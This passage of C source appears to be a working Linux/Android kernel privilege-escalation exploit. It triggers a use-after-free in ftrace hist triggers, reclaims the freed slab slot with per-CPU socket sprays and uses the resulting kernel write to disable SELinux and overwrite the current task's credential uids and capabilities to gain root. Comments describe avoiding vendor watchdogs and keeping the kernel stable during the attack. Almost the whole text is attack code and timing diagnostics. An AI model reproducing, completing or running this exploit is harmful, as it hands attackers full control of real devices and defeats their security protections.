				if (pairs[0][1] >= 0) close(pairs[0][1]);
				free(pl);
				return -1;
			}
		}
	}
	if (nsp > 0 && !getenv("EK_OLDRECL")) {
		/* ---- hold-and-capture: children cycle every cpu's freelist, we poll
		 * pay+0xE0 and freeze them the moment our payload is in the slot ---- */
		int usefast = (g_kfast == 1) || getenv("EK_KFAST") != NULL;
		int budget = getenv("EK_CAP_MS") ? atoi(getenv("EK_CAP_MS")) : 1500;
		unsigned long e0 = 0;
		long w0 = now_ms();
		int polls = 0, hit = 0, bad = 0;
		sprayers_go(sp, nsp);
		while (now_ms() - w0 < budget) {
			/* use the persistent-hist poller whenever it is armed: with kfast
			 * the kr64 poll measured 436-458 ms under spray load, pfast 13-38 ms */
			int r = (g_pf_ok || !usefast) ? pfast_read64(&e0) : kr64(p->pay + 0x0E0, &e0);
			polls++;
			if (r) bad++;
			if (r == 0 && e0 == p->pay + 0x100) { hit = 1; break; }
			usleep(usefast ? 1000 : (r ? 3000 : 0));
		}
		if (g_timing) {
			char hb[16] = "?";
			rf(TR "/events/synthetic/hbv/enable", hb, sizeof hb);
			printf("  poll %s: bad=%d/%d pf_ok=%d hbv_en=%s\n", name, bad, polls, g_pf_ok, hb);
		}
		sprayers_freeze(sp, nsp);
		pin_window_exit();
		/* the poll only proves the slot holds our bytes; it may still be on
		 * some cpu's freelist (freed by a child's recv an instant before the
		 * freeze, or freed after the last send).  Take it: 64 sends on every
		 * cpu claim the head of each freelist, so a free slot with our bytes
		 * becomes a held one before the slow verification starts. */
		made += (int)spray_percpu(pairs, g_npair, pl, 512);
		if (!hit && kr64(p->pay + 0x0E0, &e0) == 0 && e0 == p->pay + 0x100) hit = 2;
		pfast_cleanup();
		g_spin_polls += polls;
		if (g_timing) printf("  capture %s: hit=%d polls=%d in %ldms\n", name, hit, polls, now_ms() - w0);
		if (hit) {
			int tries;
			for (tries = 0; tries < 3; tries++) {
				ok = (verify_quick(p) == 0);
				if (ok || !g_verify_readfail) break;
				/* under load the slow reader itself can miss a record; the
				 * slot is held (children frozen), so simply read again */
				if (g_timing) printf("  capture %s: verify read failed (%d), retry\n", name, g_verify_readfail);
				usleep(20000);
			}
			if (ok) {
				g_spin_hits++;
				t3 = now_ms();
				g_live_sp = sp; g_live_n = nsp;	/* frozen; do_fire() hands over */
				nsp = 0;			/* do not stop them in the fallback paths */
				goto claimed;
			}
			if (g_timing) printf("  capture %s: slot lost between poll and verify\n", name);
		}
		sprayers_resume(sp, nsp);
		if (g_timing) printf("  capture %s: no capture, falling back to bursts\n", name);
	}
	t2 = now_ms();
	if (g_timing) {
		char la[64] = "";
		FILE *lf = fopen("/proc/loadavg", "r");
		if (lf) { if (fgets(la, sizeof la, lf)) { char *nl = strchr(la, '\n'); if (nl) *nl = 0; } fclose(lf); }
		printf("  phase %s: walk=%ldms h1h2=%ldms (before spray) loadavg=%s\n", name, t1 - t0, t2 - t1, la);
	}
	if (g_timing) printf("  OBS %s: slab(after del_h1)=%ld  <- should be 1 less\n", name, slab2k());
	if (g_timing) {
		/* ground truth: what does the freed hist_trigger_data slot hold right
		 * now?  pay+0xE0 is the event_file pointer we are about to fake. */
		unsigned long q0 = 0, q1 = 0;
		kr64(p->pay, &q0);
		kr64(p->pay + 0xE0, &q1);
		printf("  slot %s: after del_h1 pay=0x%lx [0]=0x%lx [0xE0]=0x%lx\n", name, p->pay, q0, q1);
	}
	/* the hist trigger removal frees the htd through RCU, so the slot is still
	 * occupied right after del_h1 - measured: contents unchanged for the first
	 * rounds, then a freelist pointer appears.  Wait one grace period first. */
	{
		int wms = getenv("EK_WAIT_MS") ? atoi(getenv("EK_WAIT_MS")) : 40;
		usleep((useconds_t)wms * 1000);
	}
	/* slab counters turned out useless as a free signal (percpu caching keeps
	 * them flat), so spray immediately and let the wide burst cover it */
	if (getenv("EK_FREECHK")) {
		/* kfree() only rewrites s->offset (about 0x400 for kmalloc-2k);
		 * [0xE0] and slabinfo never move, so watch 0x400 instead. */
		unsigned long q400 = 0, qe0 = 0;
		kr64(p->pay + 0x400, &q400);
		kr64(p->pay + 0x0E0, &qe0);
		printf("  freechk %s: after del_h1 [400]=0x%lx [E0]=0x%lx\n", name, q400, qe0);
	}
	{
		/* 1) wait for the deferred kfree to actually land: only a non-zero
		 *    s->offset (0x400 for kmalloc-2k) proves it.  [0x0]/[0xE0] never
		 *    move and slabinfo ignores per-cpu freelists.
		 * 2) then sweep the real cpu set - the object may sit on any cpu's
		 *    freelist.  Always restore the original affinity mask. */
		unsigned long q4 = 0;
		long w0 = now_ms();
		int fastmode = (g_kfast == 1) || getenv("EK_KFAST") != NULL;
		int maxspin = (fastmode && !getenv("EK_NOWAITFREE")) ? 500 : 3;
		int hit_cpu = -1, tried = 0, snderr = 0, c;
		for (c = 0; c < maxspin; c++) {
			if (kr64(p->pay + 0x400, &q4) == 0 && q4) break;
			usleep(fastmode ? 1000 : 3000);
		}
		if (g_timing) printf("  fchk %s: t_free_ms=%ld [400]=0x%lx\n", name, now_ms() - w0, q4);
		if (pairs[0][0] >= 0 && !getenv("EK_NOSWEEP")) {
			cpu_set_t orig, one;
			int cpu, k;
			unsigned long e0 = 0;
			if (sched_getaffinity(0, sizeof orig, &orig) == 0) {
				if (g_timing) {
					printf("  cpumask %s:", name);
					for (cpu = 0; cpu < CPU_SETSIZE; cpu++)
						if (CPU_ISSET(cpu, &orig)) printf(" %d", cpu);
					printf(" (count=%d)\n", CPU_COUNT(&orig));
				}
				for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
					if (!CPU_ISSET(cpu, &orig)) continue;
					CPU_ZERO(&one);
					CPU_SET(cpu, &one);
					if (sched_setaffinity(0, sizeof one, &one) != 0) {
						if (g_timing) printf("  bind cpu=%d FAILED errno=%d uid=%d euid=%d\n",
								     cpu, errno, getuid(), geteuid());
						continue;
					}
					tried++;
					{
					int per = getenv("EK_SWEEP_N") ? atoi(getenv("EK_SWEEP_N")) : 64;
					for (k = 0; k < per; k++) {
						if (send(pairs[g_cur][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) == PAYLOAD_LEN) continue;
						/* queue full: the old pair keeps its skbs (they may
						 * already hold the freed slot) - open a fresh one
						 * instead of draining anything. */
						{
							int np[2];
							if (g_npair < NPAIR && g_npair < 32 && socketpair(AF_UNIX, SOCK_DGRAM, 0, np) == 0) {
								int bs = 8 << 20;
								setsockopt(np[0], SOL_SOCKET, SO_SNDBUF, &bs, sizeof bs);
								setsockopt(np[1], SOL_SOCKET, SO_RCVBUF, &bs, sizeof bs);
								pairs[g_npair][0] = np[0];
								pairs[g_npair][1] = np[1];
								g_pair_ok[g_npair] = 1;
								(g_npair)++;
								g_cur = g_npair - 1;
								if (send(pairs[g_cur][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) == PAYLOAD_LEN)
									continue;
							}
						}
						snderr++;
						break;
					}
					}
					if (kr64(p->pay + 0x0E0, &e0) == 0 && e0 == p->pay + 0x100) { hit_cpu = cpu; break; }
				}
				sched_setaffinity(0, sizeof orig, &orig);
			}
			if (g_timing) {
				printf("  sweep %s: hit_cpu=%d tried=%d snderr=%d pairs=%d\n",
				       name, hit_cpu, tried, snderr, g_npair);
				if (hit_cpu < 0) {
					unsigned long q4b = 0, e0b = 0;
					kr64(p->pay + 0x400, &q4b);
					kr64(p->pay + 0x0E0, &e0b);
					printf("  miss %s: [400]=0x%lx [E0]=0x%lx want=0x%lx\n",
					       name, q4b, e0b, p->pay + 0x100);
				}
			}
		}
	}
	if (getenv("EK_SELFSPRAY")) {
		/* parent-only burst on the cpu that did the delete: isolates
		 * cross-cpu freelist mismatch from a real reclaim failure */
		unsigned long q400 = 0, qe0 = 0;
		int k, sent = 0, errs = 0;
		for (k = 0; k < 32 && pairs[0][0] >= 0; k++) {
			ssize_t r = send(pairs[0][0], pl, PAYLOAD_LEN, MSG_DONTWAIT);
			if (r == PAYLOAD_LEN) sent++;
			else errs++;
		}
		kr64(p->pay + 0x400, &q400);
		kr64(p->pay + 0x0E0, &qe0);
		printf("  selfspray %s: sent=%d errs=%d [400]=0x%lx [E0]=0x%lx want_E0=0x%lx\n",
		       name, sent, errs, q400, qe0, p->pay + 0x100);
	}
if (getenv("EK_STIR") || getenv("EK_STIRREAD")) {
		/* churn kmalloc-2k between the free and the spray.  Two flavours so
		 * the effect of slab churn can be told apart from the side effects
		 * of the slow read (time, tracefs locks): EK_STIR does send+recv
		 * round trips on the same 1600-byte payload (microseconds), while
		 * EK_STIRREAD runs real hist reads that also cost ~86ms of cleanup
		 * each.  Both sit strictly before the spray. */
		int n1 = getenv("EK_STIR") ? atoi(getenv("EK_STIR")) : 0;
		int n2 = getenv("EK_STIRREAD") ? atoi(getenv("EK_STIRREAD")) : 0;
		int k;
		for (k = 0; k < n1 && pairs[0][0] >= 0; k++) {
			char junk[2048];
			if (send(pairs[0][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) == PAYLOAD_LEN)
				(void)recv(pairs[0][1], junk, sizeof junk, 0);
		}
		for (k = 0; k < n2; k++) {
			unsigned char tb[9];
			(void)kr_batch(S_INIT_TASK, tb);
		}
		if (g_timing) printf("  stir %s: skb=%d read=%d\n", name, n1, n2);
	}
	{
		int b;
		for (b = 0; b < 128 && pairs[0][0] >= 0; b++)
			if (send(pairs[0][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) == PAYLOAD_LEN) made++;
	}
	pin_window_exit();
	if (g_timing) printf("  OBS %s: slab(after burst)=%ld made=%d\n", name, slab2k(), made);
	sprayers_go(sp, nsp);	/* every cpu sprays now that the slot is really free */
	sprayers_stop(sp, nsp);	/* reap BEFORE verifying: pinned sprayers starve
				 * the reads (measured 730ms vs 17ms) */
	if (getenv("EK_SPRAYMSG")) {
		int m = msg_spray(pl, PAYLOAD_LEN, 512, 8);
		if (g_timing) printf("  msgspray: %d message(s) in %d queue(s)\n", m, g_msgq_n);
	}
	/* two-phase spray: the kfree is RCU-deferred, so a single burst can land
	 * entirely before the slot exists; a short second burst catches it */
	{
		int b, early = 0;
		for (b = 0; b < 64 && pairs[0][0] >= 0; b++)
			if (send(pairs[0][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) == PAYLOAD_LEN) early++;
		made += early;
		usleep(30000);
	}
	if (g_delay_ms > 0) usleep((useconds_t)g_delay_ms * 1000);
	/* keep 2048-byte allocations streaming so the deferred kfree is won by an skb,
	 * not by the 2024-byte hist our own verification would allocate */
	if (g_key_mode) {
		int k;
		for (k = 0; k < g_keys; k++) {
			if (add_key_one(pl, PAYLOAD_LEN, k) < 0) { if (g_dbg) printf("  add_key stopped at %d\n", k); break; }
			made++;
		}
		ok = (verify_quick(p) == 0);
		if (!ok) { printf("ABORT: key spray did not reclaim (made=%d)\n", made); free(pl); return -1; }
		goto claimed;
	}
	if (getenv("EK_FAST")) {
		/* Reference rhythm: delete -> (spray 512 + verify) x up to 4 rounds.
		 * A single verify is NOT enough on this kernel: our reader itself
		 * allocates a 2024-byte hist_trigger_data, i.e. the very object size
		 * we are fighting for, so a verify can steal the slot and only the
		 * next round can take it back. */
		int r, b;
		int rmax = getenv("EK_ROUNDS") ? atoi(getenv("EK_ROUNDS")) : 5;
		for (r = 1; r <= rmax && !ok; r++) {
			made += (int)spray_percpu(pairs, g_npair, pl, 512);
			if (g_timing) printf("  fast round %d: made=%d slab=%ld\n", r, made, slab2k());
			ok = (verify_quick(p) == 0);
			if (ok) g_gate_round = r;
			if (!ok) {
				/* Pump the freelist: the slow reader allocates a 2024-byte
				 * hist_trigger_data, the very object we are fighting for.
				 * With the fast reader nothing performs that allocation, so
				 * the slot freed by del_h1 is never rotated to the front of
				 * our per-cpu freelist.  One slow read per missed round is
				 * what the baseline gets for free from its verify. */
				/* The free lands on another cpu's freelist or in a
				 * partial slab (measured: [0x400] gains a freepointer
				 * only after our sends, and even a same-thread burst
				 * misses it).  A sustained allocation stream is what
				 * pulls a partial slab back; one read is far too few. */
				int pn = getenv("EK_PUMP") ? atoi(getenv("EK_PUMP")) : 4;
				unsigned char tb[9];
				int pk;
				for (pk = 0; pk < pn; pk++)
					(void)kr_batch(S_INIT_TASK, tb);
				usleep(40000);
			}
		}
		sprayers_stop(sp, nsp);
		if (ok) goto claimed;
		printf("  fast: %d rounds missed, falling back to the slow loop\n", rmax);
	}
	{ int stall = 0;
	for (round = 1; round <= g_rounds && !ok; round++) {
		int b, sent = 0, topup = 0;
		for (b = 0; b < 512; b++) {
			if (pairs[0][0] < 0) break;
			if (send(pairs[0][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) != PAYLOAD_LEN) break;
			made++; sent++;
		}
		if (!sent) {
			/* send buffer full (SO_SNDBUF clamps to wmem_max): drain and
			 * retry this round instead of burning it */
			char junk[2048];
			int drained = 0;
			while (recv(pairs[0][1], junk, sizeof junk, MSG_DONTWAIT) > 0) drained++;
			if (g_timing && drained) printf("  spray %s: drained %d\n", name, drained);
			if (++stall > 12) break;
			if (!drained) usleep(2000);
			round--;
			continue;
		}
		/* top-up immediately before the verify: if the RCU-deferred kfree
		 * landed during this round, these sends take the slot before the
		 * 2024-byte hist that the verify itself would allocate there */
		for (b = 0; b < 64; b++) {
			if (pairs[0][0] < 0) break;
			if (send(pairs[0][0], pl, PAYLOAD_LEN, MSG_DONTWAIT) != PAYLOAD_LEN) break;
			made++; topup++;
		}
		if (g_timing) {
			unsigned long q0 = 0, q1 = 0;
			kr64(p->pay, &q0);
			kr64(p->pay + 0xE0, &q1);
			printf("  round %d %s: sent=%d topup=%d made=%d slab=%ld slot[0]=0x%lx slot[0xE0]=0x%lx\n",
			       round, name, sent, topup, made, slab2k(), q0, q1);
		}
		ok = (verify_quick(p) == 0);
		if (!ok) {
			char junk[2048];
			int drained = 0;
			while (recv(pairs[0][1], junk, sizeof junk, MSG_DONTWAIT) > 0) drained++;
			usleep(3000);	/* let a pending RCU free land before the next round */
		}
	}
	}	/* end of stall-guarded spray block */
	if (!ok) {
		printf("ABORT: slot not reclaimed; H2 holds a dangling reference\n");
		printf("ABORT: reboot before any further trigger work\n");
		return -1;
	}
	t3 = now_ms();
	if (g_timing) printf("  time %s: walk=%ldms h1h2=%ldms spray=%ldms\n", name, t1 - t0, t2 - t1, t3 - t2);
	g_site = SITE_VERIFYFULL;
	if (!g_fast && verify_full(p) != 0) {
		printf("ABORT: quick verify passed but the full window check failed\n");
		return -1;
	}
claimed:
	if (!t3) t3 = now_ms();
	t4 = now_ms();
	if (g_timing) printf("  reads %s: %ld calls %ldms  [setup=%ldms fire=%ldms read=%ldms clean=%ldms] kf ok=%ld fail=%ld many=%ld/%ld\n",
			     name, g_kr_n, g_kr_ms, g_rd_setup, g_rd_fire, g_rd_read,
			     g_kr_ms - g_rd_setup - g_rd_fire - g_rd_read,
			     g_kf_ok, g_kf_fail, g_kf_many_ok, g_kf_many_fail);
	if (g_timing) printf("  gate %s: round=%d fast_hit=%d\n", name, g_gate_round, g_gate_fast);
	if (g_timing) printf("  sites %s: h1=%ld fpow=%ld h3=%ld gate=%ld kread=%ld vfull=%ld other=%ld\n",
			     name, g_site_n[SITE_H1], g_site_n[SITE_FPOWER], g_site_n[SITE_H3],
			     g_site_n[SITE_GATE], g_site_n[SITE_KREAD], g_site_n[SITE_VERIFYFULL],
			     g_site_n[SITE_OTHER]);
	if (g_timing) printf("  time %s: verify=%ldms total=%ldms\n", name, t4 - t3, t4 - t0);
	p->tx = pairs[0][0]; p->rx = pairs[0][1];
	memcpy(g_hand_pairs, pairs, sizeof pairs);
	stage("prep %s: slot verified made=%d spin=%d T=0x%lx V=0x%lx", name, made, g_live_sp ? 1 : 0, T, V);
	printf("  prep %s: T=0x%lx V=0x%lx made=%d spin=%d\n", name, T, V, made, g_live_sp ? 1 : 0);
	return 0;
}
/* returns 0 when the named H2 actually disappeared from the target event,
 * -1 when the removal was a silent no-op (match failed) */

/* if the trigger write hangs, report where the kernel is holding us:
 * /proc/<pid>/wchan names the function we are sleeping in */
static pid_t watchdog_start(void)
{
	pid_t pid;
	if (!getenv("EK_WD")) return -1;
	pid = fork();
	if (pid != 0) return pid;
	{
		char path[64], buf[256];
		int fd;
		usleep(2000000);
		snprintf(path, sizeof path, "/proc/%d/wchan", getppid());
		fd = open(path, O_RDONLY);
		if (fd >= 0) {
			int n = read(fd, buf, sizeof buf - 1);
			close(fd);
			if (n > 0) { buf[n] = 0; printf("  WATCHDOG: parent wchan=%s\n", buf); }
		}
		snprintf(path, sizeof path, "/proc/%d/stat", getppid());
		fd = open(path, O_RDONLY);
		if (fd >= 0) {
			int n = read(fd, buf, sizeof buf - 1);
			close(fd);
			if (n > 0) {
				char *p2 = strrchr(buf, ')');
				if (p2) printf("  WATCHDOG: parent state=%c\n", p2[2]);
			}
		}
		fflush(stdout);
		_exit(0);
	}
}

static int do_fire(const struct prep *p)
{
	char cmd[256], tb[8192];
	int rc, gone = 0;
	snprintf(cmd, sizeof cmd,
		 "!hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)", p->name);
	stage("fire %s: issuing", p->name);
	if (g_live_sp) sprayers_freeze(g_live_sp, g_live_n);
	{
		pid_t wd = watchdog_start();
		rc = wf_timed(RSS, cmd, "fire");
		if (wd > 0) kill(wd, SIGKILL);
	}
	if (g_live_sp) {
		/* The slot must stay allocated after the fire: when the write
		 * installs task->real_cred / task->cred it points INTO this skb
		 * (pay + CRED_OFF).  Releasing the holder makes the task's cred a
		 * dangling pointer - the next sched_setaffinity() walks it in
		 * selinux_task_setscheduler() and Oopses (reproduced in QEMU,
		 * mode_ksu: crash right after the kb fire, pc=selinux_task_setscheduler).
		 * So the frozen children stay parked until this process exits
		 * (atexit sprayers_release_all).  EK_HANDOVER=1 moves the slot to
		 * our own socket instead, with a verifying read. */
		if (rc == 0 && getenv("EK_HANDOVER")) {
			unsigned long v = 0;
			usleep(50000);
			sprayers_handover(g_live_sp, g_live_n, g_hand_pairs, g_shm ? g_shm : (const unsigned char *)"", PAYLOAD_LEN);
			(void)v;
		} else
			sprayers_park(g_live_sp, g_live_n);
	}
	if (rc < 0) {
		printf("  fire %s: write failed errno=%d\n", p->name, g_wf_err);
		dump_file(RSS, "rss_stat trigger");
	}
	/* Reference behaviour: do NOT read the trigger file back after the fire.
	 * That read runs while the probes are parked and our fake structures are
	 * still live, and on this kernel it is what makes a following prep hang.
	 * When the check is skipped, a successful write is the completion signal. */
	if (rc == 0 && getenv("EK_GONECHK"))
		gone = 1;
	else if (rc == 0 && rf(RSS, tb, sizeof tb) > 0)
		gone = strstr(tb, p->name) ? 0 : 1;
	stage("fire %s: returned rc=%d gone=%d", p->name, rc, gone);
	if (g_timing) printf("  fire %s: rc=%d gone=%d\n", p->name, rc, gone);
	if (g_dbg) {
		printf("  fire %s: H2 %s\n", p->name, gone ? "removed" : "STILL REGISTERED");
		dump_file(POW, "power trigger after fire");
	}
	return gone ? 0 : -1;
}

/* first write of any session must clear ok_to_free_tracepoints: the write lands
 * before release_probes(), which then parks our skb instead of kfree()ing it */
static int arm_oktf(void)
{
	if (getenv("EK_NOARM")) { printf("arm: skipped (EK_NOARM)\n"); return 0; }
	struct prep a;
	struct oldcred none = {0};
	unsigned long v = 0, back = 0;
	if (kr64(S_OK_TO_FREE, &v)) { printf("arm: cannot read ok_to_free_tracepoints\n"); return -1; }
	if ((v & 0xff) == 0) { printf("arm: ok_to_free already 0\n"); return 0; }
	printf("arm: ok_to_free=0x%lx -> 0x%lx\n", v, v & ~0xffUL);
	if (do_prep(&a, tname("h2a"), S_OK_TO_FREE, v & ~0xffUL, &none, 0)) return -1;
	do_fire(&a);
	if (kr64(S_OK_TO_FREE, &back) || (back & 0xff) != 0) {
		printf("arm: write did not take (0x%lx)\n", back);
		return -1;
	}
	printf("arm: ok_to_free=0x%lx (probes parked)\n", back);
	return 0;
}

/* a leftover cc_99235 trigger means an earlier attempt left a dangling hist_data;
 * creating a fresh hist on that event panics the kernel, so refuse */
static int leftover_check(void)
{
	static char buf[8192];
	if (rf(RSS, buf, sizeof buf) > 0 && strstr(buf, "cc_99235")) {
		printf("REFUSE: rss_stat still carries a cc_99235 trigger\n");
		printf("        reboot first (slide/profile are per boot anyway)\n");
		return -1;
	}
	if (rf(POW, buf, sizeof buf) > 0 && strstr(buf, "name=h1x")) {
		printf("REFUSE: leftover h1x hist on power/suspend_resume\n");
		return -1;
	}
	return 0;
}

/* ---------- modes ---------- */
static int mode_probe(void)
{
	unsigned long v;
	printf("probe: pid=%d uid=%d\n", getpid(), getuid());
	if (!kr64(S_SELINUX_STATE, &v)) printf("selinux_state      = 0x%lx\n", v);
	if (!kr64(S_NAMED_TRIGGERS, &v)) printf("named_triggers.next= 0x%lx\n", v);
	if (!kr64(S_INIT_TASK + T_TASKS, &v)) printf("init_task.tasks    = 0x%lx\n", v);
	return 0;
}
static int mode_walkdbg(void)
{
	unsigned long pay = 0, fp = 0;
	char cmd[256];
	wf(SYN, "cc_99235 int val");
	wf(POW, "!hist:name=h1x:keys=common_pid");
	/* drop leftovers from an earlier attempt on this boot: a stale field-var hist
	 * on the power event makes find_h3() return the wrong node */
	wf(POW, "!hist:name=h1x:keys=common_pid");
	wf(POW, "!hist:keys=common_pid:synthetic_val=val");
	if (wf(POW, "hist:name=h1x:keys=common_pid") < 0) { printf("H1 failed\n"); return 1; }
	if (named_h1(&pay)) { printf("named_h1 failed\n"); goto out; }
	printf("pay=0x%lx\n", pay);
	if (find_fpower(pay, &fp)) { printf("fpower failed\n"); goto out; }
	printf("fp=0x%lx\n", fp);
	snprintf(cmd, sizeof cmd, "hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)", tname("dbg"));
	if (wf(RSS, cmd) < 0) { printf("H2 failed\n"); goto out; }
	{
		unsigned long h3t = 0;
		if (find_h3(fp, pay, &h3t, NULL)) printf("h3 failed\n");
		else printf("h3t=0x%lx\n", h3t);
		wf(RSS, "!");	/* no-op */
		snprintf(cmd, sizeof cmd, "!hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)", tname("dbg"));
		wf(RSS, cmd);
	}
out:
	wf(POW, "!hist:name=h1x:keys=common_pid");
	wf(SYN, "!cc_99235");
	return 0;
}
static int mode_selftest(void)
{
	struct prep p;
	struct oldcred old = {0};
	unsigned long got = 0;
	printf("selftest: pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (arm_oktf()) { printf("selftest: arm failed, stop\n"); return 1; }
	if (do_prep(&p, tname(g_tag), 0, 0, &old, 0)) { printf("prep failed\n"); return 1; }
	printf("self-write target=0x%lx\n", p.pay + SELFTEST_OFF);
	do_fire(&p);
	if (kr64(p.pay + SELFTEST_OFF, &got) == 0)
		printf("readback=0x%lx %s\n", got, got == MAGIC ? "WRITE-OK" : "NO-WRITE");
	if (g_dbg) {
		unsigned long o;
		unsigned long offs[] = {0x010, 0x0E0, 0x138, 0x140, 0x148, 0x150, 0x154, 0x2D8, 0x308, 0x318, 0x4C0, 0x598, 0x5A8, 0x5C0};
		for (o = 0; o < sizeof offs / sizeof offs[0]; o++) {
			unsigned long v = 0;
			if (kr64(p.pay + offs[o], &v) == 0) printf("  dump +0x%03lx = 0x%lx\n", offs[o], v);
		}
	}
	wf(SYN, "!cc_99235");
	return got == MAGIC ? 0 : 1;
}

/* 99491-style: never repoint task->cred (the fake object would live outside
 * cred_jar and be spotted by vendor watchdogs).  Instead COW the cred with
 * setfsuid() and patch its fields in place with 9 eight-byte writes. */
static int patch_field(const struct oldcred *old, unsigned long cred,
		       unsigned long off, unsigned long val, const char *tag)
{
	struct prep p;
	stage("field %s: cred+0x%lx = 0x%lx", tag, off, val);
	if (do_prep(&p, tname(tag), cred + off, val, old, 0)) return -1;
	if (do_fire(&p)) {
		printf("  field %s: FIRE-NOOP (H2 never matched)\n", tag);
		if (!getenv("EK_FORCE")) return -2;
		return 0;
	}
	{
		unsigned long back = 0;
		if (!kr64(cred + off, &back))
			printf("  field %s: readback=0x%lx %s\n", tag, back, back == val ? "OK" : "MISMATCH");
	}
	return 0;
}

static int mode_chain_fields(void)
{
	struct oldcred old = {0};
	struct prep pe;
	unsigned long task = 0, cred = 0, v;
	const unsigned long uid_word = FAKE_UID;		/* uid | gid<<32 */
	int i;
	struct { unsigned long off; unsigned long val; const char *tag; } w[] = {
		{0x04, 0, "uidgid"}, {0x0c, 0, "suidsgid"},
		{0x14, 0, "euidgid"}, {0x1c, 0, "fsuidgid"},
		{0x28, 0, "capinh"}, {0x30, 0, "capprm"},
		{0x40, 0, "capbset"}, {0x48, 0, "capamb"},
		{0x38, 0, "capeff"},
	};

	setsid();
	signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
	signal(SIGILL, on_sig); signal(SIGSYS, on_sig); signal(SIGPIPE, on_sig);
	pin_cpu_auto();
	printf("chain(fields): pid=%d uid=%d\n", getpid(), getuid());
	if (leftover_check()) return 9;
	wf(SYN, "cc_99235 int val");
	if (find_task(&task)) { printf("task walk failed\n"); return 1; }
	if (kr64(task + T_CRED, &cred) || !cred) { printf("cred read failed\n"); return 1; }

	/* force a private copy of the cred so the shell's cred is untouched */
	syscall(151 /* setfsuid */, getuid());
	{
		unsigned long cred2 = 0;
		if (kr64(task + T_CRED, &cred2) == 0 && cred2 && cred2 != cred) cred = cred2;
	}
	printf("task=0x%lx cred=0x%lx\n", task, cred);
	old.ptr = cred;

	for (i = 0; i < 9; i++) w[i].val = (i < 4) ? uid_word : FAKE_CAPS;
	if (arm_oktf()) goto out;
	if (g_test_field) {
		unsigned long back0 = 0, back4 = 0;
		if (patch_field(&old, cred, 0x04, FAKE_UID, "tf")) { printf("tf failed\n"); goto out; }
		kr64(cred, &back0); kr64(cred + 4, &back4);
		printf("readback cred=0x%lx +4=0x%lx uid=%u\n", back0, back4, (unsigned)getuid());
		goto out;
	}
	if (!g_noselinux) {
		if (kr64(S_SELINUX_STATE, &v) == 0 &&
		    do_prep(&pe, tname("h2e2"), S_SELINUX_STATE, v & ~0xffUL, &old, 0) == 0)
			do_fire(&pe);
	}
	for (i = 0; i < 9 && i < g_nfields; i++) {
		if (patch_field(&old, cred, w[i].off, w[i].val, w[i].tag)) { printf("field %s failed\n", w[i].tag); goto out; }
	}
	printf("after fields: uid=%u euid=%u (expect %u)\n", (unsigned)getuid(), (unsigned)geteuid(), (unsigned)FAKE_UID);
	stage("after fields: uid=%u euid=%u", (unsigned)getuid(), (unsigned)geteuid());

out:
	wf(SYN, "!cc_99235");
	return getuid() == (unsigned)FAKE_UID ? 0 : 2;
}


/* ---------- root: 9-field cred patch + kptr + module load ---------- */

/* One UAF write per process: the first fire leaves parked tracepoint probes
 * pointing at our skb, and a second prep in the same process either hangs or
 * dies walking that state.  Fork a child per write and park it, so every
 * write starts from a clean kernel view. */

/* dump everything a hung child can tell us, to a file that survives a reboot */
static void wd_dump(pid_t pid, const char *why)
{
	char path[96], buf[512];
	int fd, n;
	FILE *lg = fopen("/data/local/tmp/wd.log", "a");

	if (!lg) return;
	fprintf(lg, "=== %s pid=%d why=%s\n", tstamp(), pid, why);
#define DUMPF(fmt, ...) do { \
	snprintf(path, sizeof path, fmt, pid); \
	fd = open(path, O_RDONLY); \
	if (fd >= 0) { n = read(fd, buf, sizeof buf - 1); close(fd); \
		if (n > 0) { char *nl; buf[n] = 0; while ((nl = strchr(buf, '\n'))) *nl = ' '; \
			fprintf(lg, "  %-12s %s\n", #__VA_ARGS__, buf); } } } while (0)
	snprintf(path, sizeof path, "/proc/%d/wchan", pid);
	fd = open(path, O_RDONLY);
	if (fd >= 0) { n = read(fd, buf, sizeof buf - 1); close(fd); if (n > 0) { buf[n] = 0; fprintf(lg, "  wchan        %s\n", buf); } }
	snprintf(path, sizeof path, "/proc/%d/stat", pid);
	fd = open(path, O_RDONLY);
	if (fd >= 0) { n = read(fd, buf, sizeof buf - 1); close(fd); if (n > 0) { char *r = strrchr(buf, ')'); if (r) fprintf(lg, "  state        %c\n", r[2]); } }
	snprintf(path, sizeof path, "/proc/%d/syscall", pid);
	fd = open(path, O_RDONLY);
	if (fd >= 0) { n = read(fd, buf, sizeof buf - 1); close(fd); if (n > 0) { buf[n] = 0; fprintf(lg, "  syscall      %s", buf); } }
	fprintf(lg, "  slab2k       %ld\n", slab2k());
	fflush(lg);
	fclose(lg);
#undef DUMPF
}

static int single_write(unsigned long T, unsigned long V, const char *tag)
{
	int fds[2];
	pid_t pid;
	char res = -1;

	if (pipe(fds) != 0) return -1;
	pid = fork();
	if (pid == 0) {
		struct oldcred none = {0};
		struct prep p;
		unsigned long back = 0;
		int ok = -1;
		close(fds[0]);
		signal(SIGSEGV, on_sig); signal(SIGBUS, on_sig); signal(SIGABRT, on_sig);
		if (g_kfast == 1) {
			/* The kfast filter is pinned to the parent's tid, but the write preps run
			 * in this forked child - so the parent's gettid-only filter silently
			 * dropped every kfast read here (2026-12-16: 33 fails per prep, all reads
			 * fell back to the 28ms slow path).  Allow the child's tid as well; the
			 * kprobe fetches read the calling task's own syscall registers. */
			char f[80];
			int me = (int)syscall(178);
			snprintf(f, sizeof f, "common_pid == %d || common_pid == %d", g_kfast_tid, me);
			if (wf("/sys/kernel/tracing/events/kprobes/ekread/filter", f) == 0) {
				if (g_timing) printf("  kfast filter: %s\n", f);
			}
		}
		if (do_prep(&p, tname(tag), T, V, &none, 0) == 0) {
			(void)do_fire(&p);
			if (kr64(T, &back) == 0 && back == V) ok = 0;
		}
		if (write(fds[1], &ok, 1) != 1) {}
		for (;;) sleep(600);	/* park: keeps the skb and fake structures */
	}
	close(fds[1]);
	{
		int waited = 0;
		for (;;) {
